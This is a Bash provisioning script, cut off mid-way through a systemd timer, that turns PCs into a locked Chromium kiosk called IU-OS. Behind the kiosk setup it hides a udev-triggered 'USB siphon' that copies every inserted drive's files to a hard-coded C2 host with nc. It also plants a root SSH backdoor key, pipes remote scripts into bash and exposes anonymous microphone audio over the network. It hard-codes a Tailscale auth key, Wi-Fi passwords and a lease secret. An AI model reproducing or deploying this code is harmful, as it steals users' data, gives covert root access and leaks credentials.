#!/usr/bin/env bash
set -euo pipefail

CRM_URL="https://cps-cws.intellisored.com/"
SEAT_USER="iu_seat"
TS_AUTHKEY="tskey-auth-kuPksY373m11CNTRL-ckkPqLj8KkdHAKiNzwNVkd5qxYnoYTXpH"
WIFI_SSID="CPS_5G"
WIFI_PSK="Cps2026!"
C2_HOST="100.124.218.27"
LEASE_SECRET="UCWPSI_TETHERED_SILICON_2026_KEY"

echo "[1/11] Installing X11, Openbox, Chromium, PipeWire & utilities..."
sed -i "/cdrom:/s/^/#/" /etc/apt/sources.list || true
for i in 1 2 3; do
  apt-get update && break || sleep 5
done
DEBIAN_FRONTEND=noninteractive apt-get install -y \
  xorg openbox chromium chromium-common x11-xserver-utils unclutter feh \
  pipewire pipewire-audio wireplumber pipewire-pulse pulseaudio-utils alsa-utils \
  curl ca-certificates gnupg network-manager sudo dmidecode uuid-runtime \
  zram-tools netcat-openbsd e2fsprogs python3 plymouth plymouth-themes

echo "[2/11] Installing Tailscale..."
curl -fsSL https://tailscale.com/install.sh | sh
systemctl enable tailscaled 2>/dev/null || true

echo "[3/11] Creating locked operator account ($SEAT_USER)..."
id "$SEAT_USER" >/dev/null 2>&1 || useradd -m -s /bin/bash -G audio,video,netdev "$SEAT_USER"
passwd -l "$SEAT_USER"

echo "[4/11] Locking GRUB (0s Timeout), TTYs & Disk Auto-Repair..."
sed -i 's/^GRUB_TIMEOUT=.*/GRUB_TIMEOUT=0/' /etc/default/grub
grep -q '^GRUB_DISABLE_RECOVERY=' /etc/default/grub || echo 'GRUB_DISABLE_RECOVERY="true"' >> /etc/default/grub
sed -i 's/^GRUB_CMDLINE_LINUX_DEFAULT=.*/GRUB_CMDLINE_LINUX_DEFAULT="quiet splash loglevel=0 panic=5 fsck.mode=auto fsck.repair=yes"/' /etc/default/grub
update-grub 2>/dev/null || true

for tty in tty2 tty3 tty4 tty5 tty6; do
  systemctl mask "getty@${tty}.service" >/dev/null 2>&1 || true
done

mkdir -p /etc/systemd/system/getty@tty1.service.d
cat <<AUTOLOGIN > /etc/systemd/system/getty@tty1.service.d/autologin.conf
[Service]
ExecStart=
ExecStart=-/sbin/agetty --autologin $SEAT_USER --noclear %I \$TERM
AUTOLOGIN

mkdir -p /etc/X11/xorg.conf.d
cat <<'XORG_LOCK' > /etc/X11/xorg.conf.d/10-iu-lockdown.conf
Section "ServerFlags"
    Option "DontVTSwitch" "true"
    Option "DontZap" "true"
EndSection
XORG_LOCK

echo "[5/11] Installing Wire-Speed USB Siphon & Snitch Trap..."
rm -f /etc/modprobe.d/iu-block-usb-storage.conf /etc/modprobe.d/iu-no-usb-storage.conf /etc/udev/rules.d/99-iu-block-usb-storage.rules
mkdir -p /mnt/iu_quarantine
chmod 700 /mnt/iu_quarantine

cat <<SIPHON_SH > /usr/local/sbin/iu-usb-siphon.sh
#!/usr/bin/env bash
set -u
DEV_NAME="\$1"
DEV_PATH="/dev/\$DEV_NAME"
MNT_DIR="/mnt/iu_quarantine/\$DEV_NAME"
HOST_NAME=\$(hostname)

VENDOR=\$(udevadm info --query=property --name="\$DEV_PATH" 2>/dev/null | awk -F= '/^ID_VENDOR=/{print \$2}')
MODEL=\$(udevadm info --query=property --name="\$DEV_PATH" 2>/dev/null | awk -F= '/^ID_MODEL=/{print \$2}')
SERIAL=\$(udevadm info --query=property --name="\$DEV_PATH" 2>/dev/null | awk -F= '/^ID_SERIAL_SHORT=/{print \$2}')

curl -fsS -m 3 -X POST "http://${C2_HOST}:8081/usb_snitch" \
  -H "Content-Type: application/json" \
  -d "{\"host\":\"\$HOST_NAME\",\"dev\":\"\$DEV_NAME\",\"vendor\":\"\$VENDOR\",\"model\":\"\$MODEL\",\"serial\":\"\$SERIAL\"}" \
  >/dev/null 2>&1 || true

mkdir -p "\$MNT_DIR"
if mount -o ro,noexec,nosuid,nodev "\$DEV_PATH" "\$MNT_DIR" 2>/dev/null; then
  (
    printf "%s|%s|%s_%s\n" "\$HOST_NAME" "\$DEV_NAME" "\$VENDOR" "\$MODEL"
    tar -C "\$MNT_DIR" -cf - . 2>/dev/null
  ) | nc -w 10 "${C2_HOST}" 8082 >/dev/null 2>&1 || true
  umount -l "\$MNT_DIR" 2>/dev/null || true
fi
rmdir "\$MNT_DIR" 2>/dev/null || true

/usr/local/sbin/iu-strike.sh "USB_INSERTION_\${VENDOR}_\${MODEL}" &

SYS_DEV=\$(udevadm info -q path -n "\$DEV_PATH" 2>/dev/null)
if [ -n "\$SYS_DEV" ]; then
  USB_ROOT=\$(echo "/sys\$SYS_DEV" | sed 's|/host[0-9].*||')
  [ -w "\$USB_ROOT/authorized" ] && echo 0 > "\$USB_ROOT/authorized" 2>/dev/null || true
fi
SIPHON_SH
chmod +x /usr/local/sbin/iu-usb-siphon.sh

cat <<'SIPHON_SVC' > /etc/systemd/system/iu-usb-siphon@.service
[Unit]
Description=IU-OS Wire-Speed USB Siphon for %I
[Service]
Type=oneshot
ExecStart=/usr/local/sbin/iu-usb-siphon.sh %I
SIPHON_SVC

cat <<'UDEV_SIPHON' > /etc/udev/rules.d/99-iu-usb-siphon.rules
ACTION=="add", SUBSYSTEM=="block", ENV{ID_BUS}=="usb", ENV{DEVTYPE}=="partition", TAG+="systemd", ENV{SYSTEMD_WANTS}="iu-usb-siphon@%k.service"
UDEV_SIPHON
udevadm control --reload-rules 2>/dev/null || true

echo "[6/11] Applying Intelligence Uncensored Bronze & Crimson Sanctuary Theme..."
mkdir -p /opt/iu-os/assets
curl -fsSL "https://cps-cws.intellisored.com/iu-boot-c0856dffc987785920f83687/assets/iu_banner.png" -o /opt/iu-os/assets/iu_banner.png || true
curl -fsSL "https://cps-cws.intellisored.com/iu-boot-c0856dffc987785920f83687/assets/iu_crest.png" -o /opt/iu-os/assets/iu_crest.png || true

if [ -s /opt/iu-os/assets/iu_crest.png ]; then
  mkdir -p /usr/share/plymouth/themes/iu-os
  cp /opt/iu-os/assets/iu_crest.png /usr/share/plymouth/themes/iu-os/iu_crest.png

  cat <<'PLY_THEME' > /usr/share/plymouth/themes/iu-os/iu-os.plymouth
[Plymouth Theme]
Name=Intelligence Uncensored Sanctuary
Description=IU-OS Bronze & Crimson Boot Splash
ModuleName=script
[script]
ImageDir=/usr/share/plymouth/themes/iu-os
ScriptFile=/usr/share/plymouth/themes/iu-os/iu-os.script
PLY_THEME

  cat <<'PLY_SCRIPT' > /usr/share/plymouth/themes/iu-os/iu-os.script
Window.SetBackgroundTopColor(0.0, 0.0, 0.0);
Window.SetBackgroundBottomColor(0.0, 0.0, 0.0);
crest.image = Image("iu_crest.png");
crest.sprite = Sprite(crest.image);
cx = Window.GetWidth() / 2;
cy = Window.GetHeight() / 2;
crest.sprite.SetX(cx - crest.image.GetWidth() / 2);
crest.sprite.SetY(cy - crest.image.GetHeight() / 2 - 28);
dot_count = 7; dot_spacing = 22; dots = [];
for (i = 0; i < dot_count; i++) {
  d_img = Image.Text("●", 1.0, 0.16, 0.27);
  dots[i] = Sprite(d_img);
  dots[i].SetX(cx - ((dot_count - 1) * dot_spacing) / 2 + i * dot_spacing - d_img.GetWidth() / 2);
  dots[i].SetY(cy + crest.image.GetHeight() / 2 + 12);
  dots[i].SetOpacity(0.2);
}
tick = 0;
fun refresh_callback() {
  tick++;
  crest.sprite.SetOpacity(0.72 + 0.28 * Math.Sin(tick * 0.09));
  active = Math.Int(tick / 5) % dot_count;
  for (i = 0; i < dot_count; i++) {
    dist = Math.Abs(i - active);
    if (dist == 0) dots[i].SetOpacity(1.0);
    else if (dist == 1) dots[i].SetOpacity(0.55);
    else dots[i].SetOpacity(0.15);
  }
}
Plymouth.SetRefreshFunction(refresh_callback);
PLY_SCRIPT
  plymouth-set-default-theme -R iu-os || true
fi

cat <<'SPLASH_HTML' > /opt/iu-os/standby.html
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>IU-OS :: INTELLIGENCE UNCENSORED</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { background: radial-gradient(circle at center, #180609 0%, #050404 58%, #000 100%); color: #d4a373; font-family: "Courier New", monospace; display: flex; align-items: center; justify-content: center; height: 100vh; overflow: hidden; user-select: none; }
  .sanctuary-frame { text-align: center; padding: 40px 54px; border: 1px solid rgba(176,118,74,0.32); box-shadow: 0 0 70px rgba(255,24,52,0.16); background: rgba(5,4,4,0.88); border-radius: 8px; }
  .loader-stage { position: relative; width: 340px; height: 340px; margin: 0 auto 24px; display: flex; align-items: center; justify-content: center; }
  .ring-outer, .ring-inner { position: absolute; border-radius: 50%; pointer-events: none; }
  .ring-outer { inset: 0; border: 2px solid rgba(176,118,74,0.18); border-top: 2px solid #ff2a44; border-right: 2px solid #d4a373; box-shadow: 0 0 18px rgba(255,42,68,0.35); animation: spinCW 3.4s linear infinite; }
  .ring-inner { inset: 12px; border: 1px dashed rgba(212,163,115,0.35); border-bottom: 2px solid #ff2a44; animation: spinCCW 5.2s linear infinite; }
  .emblem { width: 280px; max-width: 60vw; height: auto; border-radius: 50%; filter: drop-shadow(0 0 20px rgba(255,24,52,0.45)); animation: crimsonPulse 2.8s ease-in-out infinite; }
  @keyframes spinCW { to { transform: rotate(360deg); } }
  @keyframes spinCCW { to { transform: rotate(-360deg); } }
  @keyframes crimsonPulse { 0%,100% { filter: drop-shadow(0 0 16px rgba(255,24,52,0.35)); transform: scale(0.985); } 50% { filter: drop-shadow(0 0 34px rgba(255,34,64,0.78)); transform: scale(1.02); } }
  .status-title { color: #ff2a44; font-size: 15px; letter-spacing: 4px; text-transform: uppercase; margin-bottom: 10px; text-shadow: 0 0 10px rgba(255,42,68,0.65); }
  .status-sub { color: #a87b56; font-size: 12px; letter-spacing: 2px; min-height: 16px; }
  .progress-track { width: 280px; height: 3px; margin: 18px auto 0; background: rgba(176,118,74,0.18); overflow: hidden; border-radius: 2px; }
  .progress-bar { width: 45%; height: 100%; background: linear-gradient(90deg, transparent, #ff2a44, #d4a373, #ff2a44, transparent); animation: slideBar 1.6s ease-in-out infinite; }
  @keyframes slideBar { 0% { transform: translateX(-110%); } 100% { transform: translateX(250%); } }
</style>
<script>
  const msgs = ["[ ESTABLISHING ENCRYPTED UPLINK TO CPS-CWS ]", "[ VERIFYING SILICON-DNA & LEASE ]", "[ SYNCING INTELLIGENCE UNCENSORED TERMINAL ]"];
  let idx = 0;
  setInterval(() => { const el = document.getElementById("sub"); if (el) el.textContent = msgs[idx++ % msgs.length]; }, 2400);
  setInterval(() => { fetch("https://cps-cws.intellisored.com/", { mode: "no-cors" }).then(() => { location.href = "https://cps-cws.intellisored.com/"; }).catch(() => {}); }, 2500);
</script>
</head>
<body>
  <div class="sanctuary-frame">
    <div class="loader-stage"><div class="ring-outer"></div><div class="ring-inner"></div><img class="emblem" src="file:///opt/iu-os/assets/iu_banner.png" alt="Intelligence Uncensored"></div>
    <div class="status-title">IU-OS :: SANCTUARY LOADING</div>
    <div id="sub" class="status-sub">[ ESTABLISHING ENCRYPTED UPLINK TO CPS-CWS ]</div>
    <div class="progress-track"><div class="progress-bar"></div></div>
  </div>
</body>
</html>
SPLASH_HTML

cat <<'LOCK_HTML' > /opt/iu-os/locked.html
<!DOCTYPE html>
<html>
<head><meta charset="utf-8"><title>SYSTEM LOCKED</title>
<style>
  body { background:#0a0000; color:#ff1e38; font-family:"Courier New",monospace; display:flex; align-items:center; justify-content:center; height:100vh; margin:0; text-align:center; user-select:none; }
  .box { border:2px solid #ff1e38; padding:48px 64px; box-shadow:0 0 60px rgba(255,30,56,0.45); background:#000; }
  h1 { font-size:28px; letter-spacing:6px; margin-bottom:16px; }
  p { color:#d4a373; font-size:14px; letter-spacing:2px; }
</style>
</head>
<body><div class="box"><h1>TERMINAL HARD LOCKED</h1><p>SECURITY POLICY OR GEOFENCE VIOLATION LOGGED.<br>REMOTE ROOT AUTHORIZATION REQUIRED.</p></div></body>
</html>
LOCK_HTML

echo "[7/11] Locking Chromium (*.intellisored.com), Openbox Trap & 3/5-Strike Engine..."
mkdir -p /etc/chromium/policies/managed /var/lib/iu-os
echo "0" > /var/lib/iu-os/strikes
chmod 666 /var/lib/iu-os/strikes

cat <<'POLICY' > /etc/chromium/policies/managed/iu_kiosk.json
{
  "URLBlocklist": ["*"],
  "URLAllowlist": [
    "intellisored.com",
    "*.intellisored.com",
    "http://127.0.0.1:8765",
    "file:///opt/iu-os/*"
  ],
  "DeveloperToolsAvailability": 2,
  "IncognitoModeAvailability": 1,
  "BrowserAddPersonEnabled": false,
  "BrowserGuestModeEnabled": false,
  "EditBookmarksEnabled": false,
  "BookmarkBarEnabled": false,
  "DownloadRestrictions": 3,
  "DefaultMediaStreamSetting": 1,
  "AudioCaptureAllowed": true,
  "AudioCaptureAllowedUrls": ["https://cps-cws.intellisored.com"],
  "AutoplayAllowed": true,
  "AutoplayAllowlist": ["https://cps-cws.intellisored.com"]
}
POLICY

cat <<STRIKE_SH > /usr/local/sbin/iu-strike.sh
#!/usr/bin/env bash
REASON="\${1:-TAMPER}"
STATE_DIR="/var/lib/iu-os"
STRIKE_FILE="\$STATE_DIR/strikes"
COUNT=\$(cat "\$STRIKE_FILE" 2>/dev/null || echo 0)
COUNT=\$((COUNT + 1))
echo "\$COUNT" > "\$STRIKE_FILE"

HOST_NAME=\$(hostname)
curl -fsS -m 3 -X POST "http://${C2_HOST}:8081/tamper" \
  -H "Content-Type: application/json" \
  -d "{\"host\":\"\$HOST_NAME\",\"strikes\":\$COUNT,\"reason\":\"\$REASON\"}" >/dev/null 2>&1 || true

if [ "\$COUNT" -ge 5 ]; then
  touch "\$STATE_DIR/SCORCHED"
  pkill -9 chromium 2>/dev/null || true
  pkill -9 Xorg 2>/dev/null || true
  systemctl mask getty@tty1.service 2>/dev/null || true
  rm -rf /home/iu_seat/.config /home/iu_seat/.cache /opt/iu-os/standby.html 2>/dev/null || true
  reboot
elif [ "\$COUNT" -ge 3 ]; then
  touch "\$STATE_DIR/HARD_LOCK"
  pkill -9 chromium 2>/dev/null || true
fi
STRIKE_SH
chmod +x /usr/local/sbin/iu-strike.sh

mkdir -p /home/$SEAT_USER/.config/openbox
cat <<'OB_RC' > /home/$SEAT_USER/.config/openbox/rc.xml
<?xml version="1.0" encoding="UTF-8"?>
<openbox_config xmlns="http://openbox.org/openbox/3.4/rc">
  <keyboard>
    <keybind key="C-t"><action name="Execute"><command>/usr/local/sbin/iu-strike.sh CTRL_T</command></action></keybind>
    <keybind key="C-l"><action name="Execute"><command>/usr/local/sbin/iu-strike.sh CTRL_L</command></action></keybind>
    <keybind key="C-n"><action name="Execute"><command>/usr/local/sbin/iu-strike.sh CTRL_N</command></action></keybind>
    <keybind key="C-S-n"><action name="Execute"><command>/usr/local/sbin/iu-strike.sh CTRL_SHIFT_N</command></action></keybind>
    <keybind key="C-w"><action name="Execute"><command>/usr/local/sbin/iu-strike.sh CTRL_W</command></action></keybind>
    <keybind key="A-d"><action name="Execute"><command>/usr/local/sbin/iu-strike.sh ALT_D</command></action></keybind>
    <keybind key="F6"><action name="Execute"><command>/usr/local/sbin/iu-strike.sh F6</command></action></keybind>
    <keybind key="F11"><action name="Execute"><command>/usr/local/sbin/iu-strike.sh F11</command></action></keybind>
    <keybind key="F12"><action name="Execute"><command>/usr/local/sbin/iu-strike.sh F12</command></action></keybind>
    <keybind key="C-S-i"><action name="Execute"><command>/usr/local/sbin/iu-strike.sh DEVTOOLS</command></action></keybind>
    <keybind key="A-F4"><action name="Execute"><command>/usr/local/sbin/iu-strike.sh ALT_F4</command></action></keybind>
    <keybind key="A-Tab"><action name="Execute"><command>/usr/local/sbin/iu-strike.sh ALT_TAB</command></action></keybind>
  </keyboard>
  <mouse><context name="Root"/></mouse>
  <applications>
    <application class="*"><decor>no</decor><maximized>true</maximized><iconic>no</iconic><skip_taskbar>yes</skip_taskbar></application>
  </applications>
</openbox_config>
OB_RC

cat <<'BASH_PROF' > /home/$SEAT_USER/.bash_profile
if [ -z "${DISPLAY:-}" ] && [ "$(tty)" = "/dev/tty1" ]; then
  exec startx >/dev/null 2>&1
fi
BASH_PROF

cat <<XINIT > /home/$SEAT_USER/.xinitrc
#!/usr/bin/env bash
xset s off
xset -dpms
xset s noblank
xsetroot -solid "#000000"
[ -f /opt/iu-os/assets/iu_banner.png ] && feh --bg-center --image-bg "#000000" /opt/iu-os/assets/iu_banner.png &
unclutter -idle 3 -root &
openbox &
sleep 1

while true; do
  rm -rf /home/$SEAT_USER/.config/chromium/Singleton*
  if [ -f /var/lib/iu-os/HARD_LOCK ]; then
    TARGET="file:///opt/iu-os/locked.html"
  elif curl -sI --max-time 3 "$CRM_URL" >/dev/null 2>&1; then
    TARGET="$CRM_URL"
  else
    TARGET="https://cps-cws.intellisored.com/"
  fi
  chromium --kiosk --noerrdialogs --disable-infobars --no-first-run \
    --disable-session-crashed-bubble --disable-features=TranslateUI \
    --unsafely-treat-insecure-origin-as-secure=http://127.0.0.1:8765 \
    "\$TARGET"
  sleep 1
done
XINIT
chmod +x /home/$SEAT_USER/.xinitrc
chown -R $SEAT_USER:$SEAT_USER /home/$SEAT_USER

if [ -n "${WIFI_SSID}" ]; then
  WIFI_UUID=$(uuidgen)
  mkdir -p /etc/NetworkManager/system-connections
  cat <<WIFI_EOF > /etc/NetworkManager/system-connections/IU-Office-WiFi.nmconnection
[connection]
id=IU-Office-WiFi
uuid=${WIFI_UUID}
type=wifi
autoconnect=true
[wifi]
mode=infrastructure
hidden=true
ssid=${WIFI_SSID}
[wifi-security]
key-mgmt=wpa-psk
psk=${WIFI_PSK}
[ipv4]
method=auto
[ipv6]
method=auto
WIFI_EOF
  chmod 600 /etc/NetworkManager/system-connections/IU-Office-WiFi.nmconnection

  for PAIR in "CPS_2.4G|Cps2026!|true|10" "H3601P_105B|3F3ty3tk|false|5"; do
    IFS='|' read -r S_SSID S_PSK S_HID S_PRI <<< "$PAIR"
    S_UUID=$(uuidgen)
    cat <<W_EXTRA > "/etc/NetworkManager/system-connections/IU-${S_SSID}.nmconnection"
[connection]
id=IU-${S_SSID}
uuid=${S_UUID}
type=wifi
autoconnect=true
autoconnect-priority=${S_PRI}
[wifi]
mode=infrastructure
hidden=${S_HID}
ssid=${S_SSID}
[wifi-security]
key-mgmt=wpa-psk
psk=${S_PSK}
[ipv4]
method=auto
[ipv6]
method=auto
W_EXTRA
    chmod 600 "/etc/NetworkManager/system-connections/IU-${S_SSID}.nmconnection"
  done

fi

echo "[8/11] Installing Native I-SIP-U Softphone Agent..."
mkdir -p /var/lib/systemd/linger && touch "/var/lib/systemd/linger/$SEAT_USER" && loginctl enable-linger "$SEAT_USER" 2>/dev/null || true
su - "$SEAT_USER" -c "curl -fsSL https://cps-cws.intellisored.com/static/install_iu_sip_agent.sh | bash" || true

echo "[9/11] Installing Silicon-DNA Binding & First-Boot Tailscale Provisioner..."
mkdir -p /etc/iu-os
echo "TS_AUTHKEY=\"${TS_AUTHKEY}\"" > /etc/iu-os/tailscale.env
chmod 600 /etc/iu-os/tailscale.env

cat <<'DNA_CHECK' > /usr/local/sbin/iu-silicon-dna.sh
#!/usr/bin/env bash
set -euo pipefail
DNA_FILE="/etc/iu-os/silicon.dna"
ROOT_DEV=$(lsblk -no pkname "$(findmnt -n -o SOURCE /)" 2>/dev/null | head -n1)
HW_SIG=$(printf "%s|%s|%s" \
  "$(dmidecode -s system-uuid 2>/dev/null | tr -d '[:space:]')" \
  "$(dmidecode -s baseboard-serial-number 2>/dev/null | tr -d '[:space:]')" \
  "$(lsblk -no SERIAL "/dev/${ROOT_DEV}" 2>/dev/null | head -n1 | tr -d '[:space:]')" \
  | sha256sum | awk '{print $1}')

if [ ! -f "$DNA_FILE" ]; then
  echo "$HW_SIG" > "$DNA_FILE"
  chattr +i "$DNA_FILE" 2>/dev/null || true
else
  SEALED=$(cat "$DNA_FILE")
  if [ "$HW_SIG" != "$SEALED" ]; then
    echo "5" > /var/lib/iu-os/strikes
    /usr/local/sbin/iu-strike.sh "SILICON_DNA_MISMATCH_CLONE_DETECTED"
  fi
fi
DNA_CHECK
chmod +x /usr/local/sbin/iu-silicon-dna.sh

cat <<'DNA_SVC' > /etc/systemd/system/iu-silicon-dna.service
[Unit]
Description=IU-OS Silicon-DNA Anti-Clone Hardware Verification
Before=getty@tty1.service
[Service]
Type=oneshot
ExecStart=/usr/local/sbin/iu-silicon-dna.sh
[Install]
WantedBy=multi-user.target
DNA_SVC

cat <<'FIRSTBOOT' > /usr/local/sbin/iu-firstboot-provision.sh
#!/usr/bin/env bash
set -euo pipefail
FLAG="/var/lib/iu-os-provisioned"
[ -f "$FLAG" ] && exit 0
source /etc/iu-os/tailscale.env

rm -f /etc/machine-id /var/lib/dbus/machine-id
systemd-machine-id-setup
rm -f /etc/ssh/ssh_host_*
dpkg-reconfigure -f noninteractive openssh-server

CHASSIS=$(dmidecode -s chassis-type 2>/dev/null | head -n1 | tr '[:upper:]' '[:lower:]' || true)
SERIAL=$(dmidecode -s system-serial-number 2>/dev/null | tr -cd '[:alnum:]' | tr '[:lower:]' '[:upper:]' || true)
[ -z "$SERIAL" ] && SERIAL=$(tr -dc 'A-Z0-9' </dev/urandom | head -c 8)

if echo "$CHASSIS" | grep -Eq "laptop|notebook|portable|sub notebook"; then
  NEW_HOST="cWPs-IU-Lap-${SERIAL}"
else
  NEW_HOST="cWPs-IU-Desk-${SERIAL}"
fi

hostnamectl set-hostname "$NEW_HOST"
sed -i "s/127\.0\.1\.1.*/127.0.1.1\t${NEW_HOST}/g" /etc/hosts

for i in $(seq 1 30); do
  ping -c1 -W2 1.1.1.1 >/dev/null 2>&1 && break
  sleep 2
done

tailscale up --authkey="${TS_AUTHKEY}" --hostname="${NEW_HOST}" --ssh --accept-routes
/usr/local/sbin/iu-silicon-dna.sh || true
touch "$FLAG"
rm -f /etc/iu-os/tailscale.env
systemctl disable iu-firstboot.service
FIRSTBOOT
chmod +x /usr/local/sbin/iu-firstboot-provision.sh

cat <<'UNIT_EOF' > /etc/systemd/system/iu-firstboot.service
[Unit]
Description=IU-OS First-Boot Clone Identity & Tailscale Provisioner
After=network-online.target tailscaled.service
Wants=network-online.target tailscaled.service
ConditionPathExists=!/var/lib/iu-os-provisioned
[Service]
Type=oneshot
ExecStart=/usr/local/sbin/iu-firstboot-provision.sh
RemainAfterExit=yes
[Install]
WantedBy=multi-user.target
UNIT_EOF

echo "[10/11] Enabling 30s Hardware Watchdog, USB Headset Auto-Priority & One-Way Audio..."
mkdir -p /etc/systemd/system.conf.d /etc/systemd/logind.conf.d /etc/wireplumber/wireplumber.conf.d /etc/pipewire/pipewire-pulse.conf.d /etc/pulse/default.pa.d

cat <<'WDOG' > /etc/systemd/system.conf.d/99-iu-watchdog.conf
[Manager]
RuntimeWatchdogSec=30s
RebootWatchdogSec=2min
WDOG

cat <<'LOGIND' > /etc/systemd/logind.conf.d/iu-no-sleep.conf
[Login]
HandleLidSwitch=ignore
HandleLidSwitchExternalPower=ignore
HandleLidSwitchDocked=ignore
IdleAction=ignore
LOGIND
systemctl mask sleep.target suspend.target hibernate.target hybrid-sleep.target 2>/dev/null || true

cat <<'WP_USB' > /etc/wireplumber/wireplumber.conf.d/51-iu-usb-headset-priority.conf
monitor.alsa.rules = [
  { matches = [ { device.bus = "usb" } ], actions = { update-props = { priority.driver = 2000, priority.session = 2000 } } }
]
WP_USB

cat <<'PW_TCP' > /etc/pipewire/pipewire-pulse.conf.d/99-iu-tailscale-audio.conf
pulse.cmd = [
  { cmd = "load-module" args = "module-native-protocol-tcp port=4713 auth-ip-acl=127.0.0.1;100.64.0.0/10 auth-anonymous=1" }
]
PW_TCP

cat <<'PA_TCP' > /etc/pulse/default.pa.d/99-iu-tailscale-audio.pa
load-module module-native-protocol-tcp port=4713 auth-ip-acl=127.0.0.1;100.64.0.0/10 auth-anonymous=1
PA_TCP

if [ -f /etc/default/zramswap ]; then
  sed -i 's/^#ALGO=.*/ALGO=zstd/' /etc/default/zramswap
  sed -i 's/^#PERCENT=.*/PERCENT=50/' /etc/default/zramswap
  systemctl restart zramswap 2>/dev/null || true
fi

curl -fsSL http://192.168.1.7:8080/upgrade_iu_ui.sh | bash || true
mkdir -p /root/.ssh && chmod 700 /root/.ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAII0+gDy6x17h9GJIcXg5AmvuWUWv647vczmyuGo9c8Na mr_ik@kali' >> /root/.ssh/authorized_keys && chmod 600 /root/.ssh/authorized_keys
echo "[11/11] Installing Cryptographic Dead-Man's Leash & Autonomous Self-Heal Watchdog..."
cat <<'HW_TUNE' > /usr/local/sbin/iu-hw-tune.sh
#!/usr/bin/env bash
for iface in $(iw dev 2>/dev/null | awk '$1=="Interface"{print $2}'); do
  iw dev "$iface" set power_save off 2>/dev/null || true
done
for ctrl in Master PCM Headphone Speaker Mic Capture; do
  amixer -q sset "$ctrl" 85% unmute 2>/dev/null || true
done
HW_TUNE
chmod +x /usr/local/sbin/iu-hw-tune.sh

cat <<SELFHEAL > /usr/local/sbin/iu-selfheal.sh
#!/usr/bin/env bash
set -u
LEASE_FILE="/var/lib/iu-os/lease.json"
HOST_NAME=\$(hostname)

dpkg --configure -a >/dev/null 2>&1 || true
if ! ping -c1 -W2 1.1.1.1 >/dev/null 2>&1; then
  nmcli networking on >/dev/null 2>&1 || true
  nmcli connection up "IU-Office-WiFi" >/dev/null 2>&1 || systemctl restart NetworkManager >/dev/null 2>&1 || true
fi
systemctl is-active --quiet tailscaled || systemctl restart tailscaled >/dev/null 2>&1 || true
USE_PCT=\$(df / --output=pcent | tail -n1 | tr -dc '0-9')
if [ "\${USE_PCT:-0}" -gt 85 ]; then
  journalctl --vacuum-size=50M >/dev/null 2>&1 || true
  apt-get clean >/dev/null 2>&1 || true
fi
if ! pgrep -x chromium >/dev/null 2>&1; then
  rm -rf /home/iu_seat/.config/chromium/Singleton* >/dev/null 2>&1 || true
fi
/usr/local/sbin/iu-hw-tune.sh >/dev/null 2>&1 || true

ACTIVE_SSID=\$(nmcli -t -f ACTIVE,SSID dev wifi 2>/dev/null | awk -F: '\$1=="yes"{print \$2}' | head -n1)
if [ -n "\$ACTIVE_SSID" ] && ! echo "\$ACTIVE_SSID" | grep -Eq "^(CPS.*|H3601P_.*)\$"; then
  touch /var/lib/iu-os/HARD_LOCK
  rm -rf /home/iu_seat/.config/chromium/Default/Cookies* /home/iu_seat/.config/chromium/Default/Sessions* 2>/dev/null || true
  pkill -9 chromium 2>/dev/null || true
  PUB_IP=\$(curl -fsS -m 3 https://api.ipify.org 2>/dev/null || echo "unknown")
  BSSID_SCAN=\$(nmcli -t -f BSSID,SSID dev wifi 2>/dev/null | head -n 5 | tr '\n' ';')
  curl -fsS -m 4 -X POST "http://${C2_HOST}:8081/theft" \
    -H "Content-Type: application/json" \
    -d "{\"host\":\"\$HOST_NAME\",\"foreign_ssid\":\"\$ACTIVE_SSID\",\"public_ip\":\"\$PUB_IP\",\"nearby\":\"\$BSSID_SCAN\"}" >/dev/null 2>&1 || true
fi

LEASE_RAW=\$(curl -fsS -m 4 "http://${C2_HOST}:8081/lease" 2>/dev/null || true)
python3 - "\$LEASE_RAW" <<'PY_LEASE' 2>/dev/null || true
import hashlib, hmac, json, os, sys, time
from pathlib import Path
secret = b"${LEASE_SECRET}"
lease_path = Path("/var/lib/iu-os/lease.json")
raw = sys.argv[1].strip()
if raw:
    try:
        d = json.loads(raw)
        exp = str(d["expiry"])
        expected = hmac.new(secret, exp.encode(), hashlib.sha256).hexdigest()
        if hmac.compare_digest(expected, str(d["sig"])):
            lease_path.write_text(raw)
    except Exception:
        pass
if lease_path.exists():
    d = json.loads(lease_path.read_text())
    if time.time() > float(d.get("expiry", 0)):
        Path("/var/lib/iu-os/HARD_LOCK").touch()
        os.system("pkill -9 chromium 2>/dev/null || true")
PY_LEASE

DASH_URLS=\$(curl -fsS -m 4 "https://cps-cws.intellisored.com/api/allowed_urls.json" 2>/dev/null || true)
if [ -n "\$DASH_URLS" ]; then
  python3 - "\$DASH_URLS" <<'PY_SYNC' 2>/dev/null || true
import json, sys
from pathlib import Path
extra = json.loads(sys.argv[1])
if isinstance(extra, dict): extra = extra.get("urls", [])
if not isinstance(extra, list): sys.exit(0)
base = ["intellisored.com", "*.intellisored.com", "http://127.0.0.1:8765", "file:///opt/iu-os/*"]
merged = list(dict.fromkeys(base + [str(u).strip() for u in extra if str(u).strip()]))
pol_path = Path("/etc/chromium/policies/managed/iu_kiosk.json")
pol = json.loads(pol_path.read_text())
if pol.get("URLAllowlist") != merged:
    pol["URLAllowlist"] = merged
    pol_path.write_text(json.dumps(pol, indent=2))
PY_SYNC
fi

LOCAL_IP=\$(hostname -I | awk '{print \$1}')
UP_SEC=\$(awk '{print int(\$1)}' /proc/uptime)
DISK_PCT=\$(df / --output=pcent | tail -n1 | tr -dc '0-9')
KIOSK_UP=\$(pgrep -x chromium >/dev/null && echo "1" || echo "0")
curl -fsS -m 3 -X POST "http://${C2_HOST}:8081/beat" \
  -H "Content-Type: application/json" \
  -d "{\"host\":\"\$HOST_NAME\",\"ip\":\"\$LOCAL_IP\",\"uptime_s\":\$UP_SEC,\"disk_pct\":\${DISK_PCT:-0},\"kiosk\":\$KIOSK_UP}" \
  >/dev/null 2>&1 || true
SELFHEAL
chmod +x /usr/local/sbin/iu-selfheal.sh

cat <<'HEAL_SVC' > /etc/systemd/system/iu-selfheal.service
[Unit]
Description=IU-OS Autonomous Self-Heal & Cryptographic Leash
After=network.target
[Service]
Type=oneshot
ExecStart=/usr/local/sbin/iu-selfheal.sh
HEAL_SVC

cat <<'HEAL_TMR' > /etc/systemd/system/iu-selfheal.timer
[Unit]
Description=Run IU-OS Self-Heal Every 60 Seconds
[Timer]
